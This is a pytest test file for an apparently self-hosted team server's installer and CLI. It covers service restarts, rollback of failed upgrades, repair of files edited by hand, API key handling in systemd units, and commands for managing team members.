def test_what_was_set_after_the_first_install_reaches_the_services(machine):
    config = parse(TOML)
    assert machine.install(config).startswith("installed") and machine.restarted() == ALL | {"caddy"}
    assert "nothing had changed" in machine.install(config) and not machine.ran
    host.write_env({**host.read_env(), "EMAIL_APP_PASSWORD": "abcd"})  # what set-secret does
    assert "3 service(s) restarted" in machine.install(config) and machine.restarted() == ALL
    assert "nothing had changed" in machine.install(config) and not machine.ran
    machine.install(parse(TOML.replace("team.example.com", "team2.example.com")))
    assert "caddy" in machine.restarted()


def test_an_install_that_broke_off_is_finished_by_the_next_one(machine):
    config = parse(TOML)
    machine.good = False
    with pytest.raises(host.HostError, match="did not answer"):
        machine.install(config)
    assert "caddy" not in machine.restarted()
    machine.good = True
    machine.install(config)
    assert machine.restarted() == ALL | {"caddy"}  # every file was written the first time, and nothing is taken for granted
    machine.good = False
    with pytest.raises(host.HostError):
        machine.install(parse(TOML.replace('domain = "team.example.com"', 'domain = "team.example.com"\nport_base = 9100')))
    machine.good = True
    machine.install(config)  # the old settings again: what runs is not what was last noted
    assert machine.restarted() >= ALL


def test_a_version_that_does_not_answer_leaves_its_files_nowhere(machine, monkeypatch):
    config = parse(TOML)
    machine.install(config)
    before = {p: p.read_text() for p in (*host.rendered(config), host.CADDYFILE, host.ENV_FILE)}
    machine.use("0.14.0")
    real = host.rendered
    monkeypatch.setattr(host, "rendered", lambda c: {p: text + "# new in 0.14\n" for p, text in real(c).items()})
    machine.good = False
    with pytest.raises(host.HostError, match="back on the version before"):
        machine.install(config)
    assert host.CURRENT.resolve().name == "0.13.0" and {p: p.read_text() for p in before} == before
    assert machine.restarted() >= ALL and "caddy" not in machine.restarted()
    machine.use("0.13.0")
    monkeypatch.setattr(host, "rendered", real)
    machine.good = True
    assert "nothing had changed" in machine.install(config)


def test_a_new_service_of_a_version_that_does_not_answer_is_stopped(machine):
    without = parse(TOML.replace('domain = "team.example.com"', 'domain = "team.example.com"\nweb = false'))
    machine.install(without)
    assert machine.restarted() == {"mcp", "session", "caddy"}
    machine.use("0.14.0")
    machine.good = False
    with pytest.raises(host.HostError, match="back on the version before"):
        machine.install(parse(TOML))
    assert machine.stopped == ["agentloom-team-web"] and not (host.UNITS / "agentloom-team-web.service").exists()
    assert machine.ran[-1] == ("restart", "agentloom-team-mcp", "agentloom-team-session")


def test_a_file_put_right_is_also_applied(machine):
    config = parse(TOML)
    machine.install(config)
    host.CADDYFILE.write_text("other.example.com {\n}\n")  # replaced by hand, and our line is gone
    assert "1 file(s) written" in machine.install(config) and machine.restarted() == {"caddy"}
    (host.UNITS / "agentloom-team-web.service").write_text("edited by hand")
    machine.install(config)
    assert machine.restarted() == {"web"}


def test_an_upgrade_that_is_in_place_is_not_called_failed(machine, monkeypatch):
    machine.install(parse(TOML))
    running = ["0.13.0"]
    monkeypatch.setattr(host.os, "geteuid", lambda: 0)
    monkeypatch.setattr(host, "installed_version", lambda: running[0])
    real = host.run
    monkeypatch.setattr(host, "run", lambda *c, **kw: host.subprocess.CompletedProcess(c, 0, "0.14.0", "") if "python" in c[0] else real(*c, **kw))

    def new_install(command, **kw):
        running[0] = after
        return host.subprocess.CompletedProcess(command, 1)
    monkeypatch.setattr(host.subprocess, "run", new_install)
    said, after = [], "0.14.0"
    assert host.upgrade("0.14.0", None, lambda: None, said.append) == 1 and "is in place" in said[-1]
    running[0], after = "0.13.0", "0.13.0"
    with pytest.raises(host.HostError, match="was not put in place; 0.13.0 is running"):
        host.upgrade("0.14.0", None, lambda: None, said.append)


def test_settings_the_web_server_refuses_change_nothing(machine):
    config = parse(TOML)
    machine.install(config)
    machine.caddy = False
    before = host.CADDY_SITE.read_text()
    with pytest.raises(host.HostError, match="web server does not accept"):
        machine.install(parse(TOML.replace("team.example.com", "team2.example.com")))
    assert host.CADDY_SITE.read_text() == before and not machine.ran


def test_searching_by_words_keeps_the_key_from_the_services():
    def units(text):
        return [t for p, t in host.rendered(parse(text)).items() if "EnvironmentFile" in t]

    assert len(units(TOML)) == 3 and all("UnsetEnvironment=OPENAI_API_KEY" in t for t in units(TOML))
    assert not any("UnsetEnvironment" in t for t in units(TOML + '\n[search]\nembedding_model = "text-embedding-3-small"\n'))


def test_a_key_that_does_not_work_is_found_out_before_anything_changes(tmp_path, monkeypatch, capsys):
    from agentloom_runtime.memory import embedding_provider

    path, installed = tmp_path / "team.toml", []
    path.write_text(TOML + '\n[search]\nembedding_model = "text-embedding-3-small"\n')
    monkeypatch.setenv(settings.PATH_ENV, str(path))
    monkeypatch.setattr(host, "ENV_FILE", tmp_path / "server.env")
    monkeypatch.setattr(host, "install", installed.append)
    monkeypatch.setenv(host.MODEL_KEY, "a key in the administrator's shell is not one the services have")
    assert cli.main(["reindex"]) == 2 and "set-secret OPENAI_API_KEY" in capsys.readouterr().err

    def refuse(texts, model=None):
        raise ValueError(f"no access to {model}")
    host.write_env({host.MODEL_KEY: "x"})
    monkeypatch.setattr(embedding_provider, "embed_texts", refuse)
    assert cli.main(["reindex"]) == 2 and not installed
    assert "nothing was changed" in (said := capsys.readouterr().err) and "no access to text-embedding-3-small" in said


def test_members_from_the_command_line(tmp_path, monkeypatch, capsys):
    path = tmp_path / "team.toml"
    path.write_text(TOML)
    path.chmod(0o640)
    monkeypatch.setenv(settings.PATH_ENV, str(path))
    assert cli.main(["member", "add", "dee", "--name", "Dee Example", "--email", "dee@example.com"]) == 0
    said = capsys.readouterr().out  # goes to the new member as it is: where to read, and everything they must type
    assert f"--name dee --team-of {settings.load(path).id} --service-url {settings.load(path).url} --pack general" in said
    assert "Send this to Dee Example" in said and "dee@example.com" in said and "#2-join-a-team" in said
    assert settings.load(path).member("dee") and settings.load(settings.last_good(path)).member("dee")
    assert path.stat().st_mode & 0o777 == 0o640
    before = path.read_text()
    assert cli.main(["member", "invite", "dee"]) == 0 and capsys.readouterr().out == said.removeprefix("dee is a member now. ")
    assert cli.main(["member", "invite", "nobody"]) == 2 and "there is no member nobody" in capsys.readouterr().err
    assert cli.main(["member", "add", "eli", "--name", "Eli", "--email", "not-an-address"]) == 2
    assert cli.main(["member", "remove", "ana"]) == 2  # the contact
    assert "contact" in capsys.readouterr().err and path.read_text() == before
    assert cli.main(["init"]) == 2 and path.read_text() == before
    path.unlink()  # on a server that has settings an example must not take their place
    assert cli.main(["init"]) == 2 and not path.exists() and f"cp {settings.last_good(path)} {path} && " in (said := capsys.readouterr().err)
    assert "look at its members first" in said
